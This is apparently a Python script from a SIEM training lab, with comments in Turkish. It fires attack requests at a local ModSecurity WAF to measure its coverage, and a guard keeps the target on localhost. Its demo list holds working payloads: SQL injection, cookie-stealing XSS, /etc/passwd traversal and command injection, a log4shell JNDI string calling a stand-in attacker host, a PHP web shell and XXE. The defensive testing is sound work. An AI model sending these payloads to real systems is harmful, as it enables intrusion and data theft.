#!/usr/bin/env python3
"""
WAF saldiri senaryosu -- WAF'a GERCEK saldiri istekleri gonderir.

NEDEN GEREKLI
WAF kurmak yetmez; ne yakaladigini ve neyi KACIRDIGINI gormek gerekir. Her
istek ModSecurity + OWASP CRS tarafindan gercekten degerlendirilir; 403 =
engellendi, 200 = arka uca gecti. Engellenenler denetim kaydi uretir,
waf-feed.py bunlari SIEM'e tasir. Yani bu script SIEM'i beslemez -- WAF'i
CALISTIRIR, SIEM zenginlesir.

BU BIR SIZMA TESTI DEGIL
Istekler YALNIZCA bu labin kendi WAF'ina (localhost:8090) gider. HEDEF sabit
ve localhost disina cevrilemez -- baska bir adres verilirse script durur.
Amac saldirmak degil, savunmayi olcmek.

IKI KAYNAK
1. --demo : elle yazilmis, Turkce etiketli 15 senaryo. Hizli duman testi.
2. korpus : kullanicinin kendi topladigi payloads.csv (873 web saldirisi).
   Cesitlilik burada; XSS bypass'lari, SQLi varyantlari, komut enjeksiyonu,
   dizin gecisi, SSRF, NoSQL, XXE, LFI... CRS'i genis bir yelpazeyle sinar.

KORPUS NEREDEN
Varsayilan korpus waf/payloads.csv. --file ile baska bir CSV verilebilir. CSV sutunlari: "payload","description".

CIKTI BIR KAPSAM RAPORU
Kategori kategori: kac istek gonderildi, kaci engellendi, engelleme orani.
%100 olmayan kategori WAF'in bir KOR NOKTASIDIR -- ve bu labda gorunur olmasi
iyidir: neyin gectigini bilmek, neyin engellendigini bilmek kadar degerli.

DIKKAT -- COK KAYNAKLI KURAL TETIKLENIR
Tum istekler tek kaynaktan (bu makine) gelir. 'waf-multi-vector-probe' kurali
tek kaynaktan cok sayida farkli saldiri sinifi gorunce tetiklenir; bu calisma
onu neredeyse kesin atesler ve bir alarm/ticket uretir. Beklenen davranistir.

Kullanim:
    python scripts/waf-attack.py --demo              # 15 senaryoluk duman testi
    python scripts/waf-attack.py                     # tum korpus (873)
    python scripts/waf-attack.py --limit 100         # ilk 100 payload
    python scripts/waf-attack.py --category XSS      # sadece XSS
    python scripts/waf-attack.py --list-categories   # korpustaki kategoriler
    python scripts/waf-attack.py --repeat 3          # her istegi 3 kez
"""
from __future__ import annotations

import argparse
import collections
import csv
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

LAB = Path(__file__).resolve().parent.parent

# SABIT HEDEF -- localhost disina CIKAMAZ. Guvenlik siniri, degistirilmemeli.
HEDEF = "http://localhost:8090"

YEREL_CSV = LAB / "waf" / "payloads.csv"

UA = "siem-lab-waf-test"     # loglarda lab trafigini ayirt etmek icin sabit


# --- elle yazilmis duman testi (--demo) -------------------------------------
# (ad, yol, basliklar, govde)  --  govde varsa POST
DEMO = [
    ("normal trafik", "/", {}, None),
    ("SQL injection (union)",
     "/?id=1' UNION SELECT username,password FROM users--", {}, None),
    ("SQL injection (tautoloji)", "/?id=1' OR '1'='1", {}, None),
    ("XSS (script etiketi)",
     "/?q=<script>alert(document.cookie)</script>", {}, None),
    ("XSS (olay isleyici)", "/?q=<img src=x onerror=alert(1)>", {}, None),
    ("dizin gecisi", "/?file=../../../../etc/passwd", {}, None),
    ("uzaktan kod calistirma", "/?cmd=;cat /etc/passwd", {}, None),
    ("komut enjeksiyonu", "/?x=$(whoami)", {}, None),
    ("log4shell denemesi", "/?x=${jndi:ldap://saldirgan.local/a}", {}, None),
    ("PHP kod enjeksiyonu", "/?p=<?php system($_GET['c']); ?>", {}, None),
    ("tarayici imzasi (sqlmap)", "/", {"User-Agent": "sqlmap/1.7-dev"}, None),
    ("tarayici imzasi (nikto)", "/",
     {"User-Agent": "Mozilla/5.00 (Nikto/2.1.6)"}, None),
    ("POST ile SQL injection", "/login",
     {"Content-Type": "application/x-www-form-urlencoded"},
     "username=admin'--&password=x"),
    ("XXE denemesi", "/api", {"Content-Type": "application/xml"},
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
     '"file:///etc/passwd">]><r>&x;</r>'),
    ("protokol ihlali (bos Host)", "/", {"Host": " "}, None),
]


def istek(yol: str, basliklar: dict, govde: str | None) -> int:
    """Tek istek gonderir, HTTP kodunu doner. 0 = baglanti kurulamadi."""
    url = HEDEF + yol
    veri = govde.encode("utf-8", "replace") if govde else None
    req = urllib.request.Request(
        url, data=veri, headers={"User-Agent": UA, **basliklar},
        method="POST" if veri else "GET")
    try:
        return urllib.request.urlopen(req, timeout=10).status
    except urllib.error.HTTPError as e:
        return e.code               # 403 dahil -- WAF'in engellemesi de "cevap"
    except Exception:
        return 0


def payload_istek(payload: str) -> int:
    """Bir korpus payload'unu query parametresi olarak gonderir.

    Query param, CRS'in ARGS incelemesini tetikler -- XSS, SQLi, komut
    enjeksiyonu, dizin gecisi, LFI, SSRF, NoSQL hepsi buradan yakalanir.
    Payload butun haliyle URL-kodlanir; ham hali asla URL'e girmez.
    """
    return istek("/?q=" + urllib.parse.quote(payload, safe=""), {}, None)


def korpus_yolu(verilen: str) -> Path | None:
    if verilen:
        return Path(verilen)
    if YEREL_CSV.exists():
        return YEREL_CSV
    return None


def kategori(aciklama: str) -> str:
    """'XSS - Mixed Case Bypass' -> 'XSS'. Rapor bu kirilimla ozetlenir."""
    return (aciklama or "?").split(" - ")[0].strip()


def korpus_oku(yol: Path) -> list[tuple[str, str]]:
    with open(yol, encoding="utf-8-sig", newline="") as f:
        return [(r["payload"], r.get("description", ""))
                for r in csv.DictReader(f) if r.get("payload")]


def hedef_guvenli() -> None:
    """localhost disi bir hedef sizmis olsaydi burada dururduk."""
    host = urllib.parse.urlparse(HEDEF).hostname or ""
    if host not in ("localhost", "127.0.0.1", "::1"):
        raise SystemExit(f"HEDEF localhost degil ({host}) -- reddedildi.")


def demo_calistir(repeat: int, bekle: float) -> None:
    hedef_guvenli()
    print(f"\n  DUMAN TESTI -> {HEDEF}\n")
    print(f"  {'senaryo':32s} {'kod':>4s}  sonuc")
    print(f"  {'-'*32} {'-'*4}  {'-'*24}")
    engellenen = gonderilemeyen = 0
    for ad, yol, bas, govde in DEMO:
        for _ in range(repeat):
            # Yapisal karakterler (/?=&) disinda HER SEY yuzde-kodlanir.
            # Bosluk veya tirnak ham birakilirsa istek satiri gecersiz olur,
            # urllib istisna atar ve istek HIC GITMEZ.
            enc = "/" + urllib.parse.quote(yol.lstrip("/"), safe="/?=&")
            kod = istek(enc, bas, govde)
            time.sleep(bekle)
        if kod == 0:
            # Gonderilemeyen istek WAF hakkinda HICBIR SEY soylemez.
            # "kacti" demek burada yalan olurdu: test hic yapilmadi.
            gonderilemeyen += 1
            isaret = "GONDERILEMEDI -- test yok"
        elif kod == 403:
            engellenen += 1
            isaret = "engellendi"
        elif ad == "normal trafik":
            isaret = "GECTI (beklenen)"
        else:
            isaret = "GECTI -- WAF engellemedi"
        print(f"  {ad:32s} {kod:>4d}  {isaret}")
    print(f"\n  {engellenen}/{len(DEMO)} istek engellendi.")
    if gonderilemeyen:
        print(f"  {gonderilemeyen} istek GONDERILEMEDI -- sonuca dahil degil.")


def korpus_calistir(yol: Path, kat_filtre: str, limit: int,
                    repeat: int, bekle: float) -> None:
    hedef_guvenli()
    kayitlar = korpus_oku(yol)
    if kat_filtre:
        kayitlar = [(p, a) for p, a in kayitlar
                    if kategori(a).lower() == kat_filtre.lower()]
    if limit:
        kayitlar = kayitlar[:limit]
    if not kayitlar:
        print(f"  Eslesen payload yok (kategori={kat_filtre or '-'}).")
        return

    print(f"\n  KORPUS -> {HEDEF}")
    print(f"  kaynak: {yol}")
    print(f"  gonderilecek: {len(kayitlar)} payload x {repeat}\n")

    # [gonderilen, engellenen, gonderilemeyen]
    # Gonderilemeyen istek WAF hakkinda hicbir sey soylemez; oran hesabinin
    # DISINDA tutulur. Aksi halde bir URL kodlama hatasi, WAF'in kor noktasi
    # gibi gorunur -- ve olcum yalan soylemeye baslar.
    sayac: dict[str, list[int]] = collections.defaultdict(lambda: [0, 0, 0])
    gonderilen = engellenen = gonderilemeyen = 0
    for i, (payload, aciklama) in enumerate(kayitlar, 1):
        k = kategori(aciklama)
        for _ in range(repeat):
            kod = payload_istek(payload)
            if kod == 0:
                sayac[k][2] += 1
                gonderilemeyen += 1
            else:
                sayac[k][0] += 1
                gonderilen += 1
                if kod == 403:
                    sayac[k][1] += 1
                    engellenen += 1
            time.sleep(bekle)
        if i % 100 == 0 or i == len(kayitlar):
            print(f"    ... {i}/{len(kayitlar)} payload")

    print("\n  KAPSAM RAPORU\n")
    print(f"  {'kategori':34s} {'gonderilen':>10s} {'engellenen':>10s} {'oran':>6s}")
    print(f"  {'-'*34} {'-'*10} {'-'*10} {'-'*6}")
    korduk = []
    for k in sorted(sayac, key=lambda x: -sayac[x][0]):
        g, e, b = sayac[k]
        oran = e / g * 100 if g else 0
        ek = f"   ({b} gonderilemedi)" if b else ""
        print(f"  {k[:34]:34s} {g:>10d} {e:>10d} {oran:>5.0f}%{ek}")
        if g and oran < 100:
            korduk.append((k, g - e, g))
    print(f"  {'-'*34} {'-'*10} {'-'*10} {'-'*6}")
    print(f"  {'TOPLAM':34s} {gonderilen:>10d} {engellenen:>10d} "
          f"{engellenen/gonderilen*100 if gonderilen else 0:>5.0f}%")
    if gonderilemeyen:
        print(f"\n  {gonderilemeyen} istek GONDERILEMEDI -- orana dahil degil.")

    if korduk:
        print("\n  KOR NOKTALAR -- WAF'in kacirdiklari (SIEM icin veri):")
        for k, kacan, g in korduk:
            print(f"    {k}: {kacan}/{g} istek arka uca gecti")
    else:
        print("\n  Hicbir payload gecmedi -- bu korpusa karsi tam kapsam.")

    print("\n  Denetim kayitlarini SIEM'e tasi:")
    print("    python scripts/waf-feed.py")


def main() -> None:
    ap = argparse.ArgumentParser(description="WAF saldiri senaryosu (localhost)")
    ap.add_argument("--demo", action="store_true",
                    help="korpus yerine elle yazilmis 15 senaryo")
    ap.add_argument("--file", default="", help="baska bir payload CSV'si")
    ap.add_argument("--category", default="", help="tek kategoriye filtrele")
    ap.add_argument("--limit", type=int, default=0, help="ilk N payload")
    ap.add_argument("--repeat", type=int, default=1)
    ap.add_argument("--sleep", type=float, default=0.03,
                    help="istekler arasi bekleme (sn)")
    ap.add_argument("--list-categories", action="store_true")
    a = ap.parse_args()

    yol = korpus_yolu(a.file)

    if a.list_categories:
        if not yol:
            raise SystemExit("Korpus bulunamadi.")
        say = collections.Counter(kategori(ac) for _, ac in korpus_oku(yol))
        print(f"\n  {yol}\n")
        for k, v in say.most_common():
            print(f"  {v:5d}  {k}")
        return

    if a.demo:
        demo_calistir(a.repeat, a.sleep)
        return

    if not yol:
        print("  Korpus CSV bulunamadi; --demo ile duman testi calistir.")
        return
    korpus_calistir(yol, a.category, a.limit, a.repeat, a.sleep)


if __name__ == "__main__":
    main()
